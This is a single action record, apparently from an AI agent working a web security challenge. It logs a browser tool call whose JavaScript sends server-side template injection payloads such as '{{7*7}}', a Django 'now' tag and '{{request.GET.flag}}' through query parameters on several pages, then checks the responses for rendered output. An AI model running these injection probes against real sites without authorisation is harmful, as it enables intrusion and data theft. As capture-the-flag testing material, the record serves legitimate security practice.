# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, check if any query param gets rendered in template on home/preferences pages","directly_call_identifier":"try_ssti_via_query_params_home","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","js":"(function(){\n  // Try SSTI via query params on home and other pages\n  var results = {};\n  \n  // Home page with various params\n  var payloads = ['{{7*7}}','{%now%20\"Y\"%}','{{request.GET.flag}}'];\n  \n  for(var i=0;i\u003cpayloads.length;i++){\n    var x=new XMLHttpRequest();\n    x.open('GET','/accounts/home/?q='+payloads[i]+'\u0026name='+payloads[i]+'\u0026search='+payloads[i]+'\u0026flag=test',false);\n    x.send();\n    var has49=x.responseText.indexOf('49')!==-1;\n    var has2026=x.responseText.indexOf('2026')!==-1;\n    var hasTest=x.responseText.indexOf('flag')!==-1\u0026\u0026x.responseText.indexOf('test')!==-1;\n    var scriptBlocks=Array.from(x.responseText.match(/\u003cscript[^\u003e]*\u003e([^\u003c]+)\u003c\\/script\u003e/g)||[]).filter(function(s){return s.indexOf('src')===-1\u0026\u0026s.length\u003e20;});\n    results['home_'+i]={status:x.status,has49:has49,has2026:has2026,inlinedScripts:scriptBlocks.length};\n  }\n  \n  // Preferences with params\n  var x2=new XMLHttpRequest();\n  x2.open('GET','/accounts/preferences/?name={{7*7}}\u0026email={{7*7}}',false);\n  x2.send();\n  results.pref_status=x2.status;\n  results.pref_has49=x2.responseText.indexOf('49')!==-1;\n  results.pref_snippet=x2.responseText.match(/\u003cscript[^\u003e]*\u003e[^\u003c]+\u003c\\/script\u003e/g)||[];\n  \n  // Try the homepage / with params\n  var x3=new XMLHttpRequest();\n  x3.open('GET','/?q={{7*7}}\u0026name={{7*7}}',false);\n  x3.send();\n  results.root_has49=x3.responseText.indexOf('49')!==-1;\n  results.root_scripts=(x3.responseText.match(/\u003cscript[^\u003e]*\u003e[^\u003c]+\u003c\\/script\u003e/g)||[]).filter(function(s){return s.indexOf('src')===-1;});\n  \n  return JSON.stringify(results);\n})()","op":"eval","session":"ssti-register","timeout":25}}
```

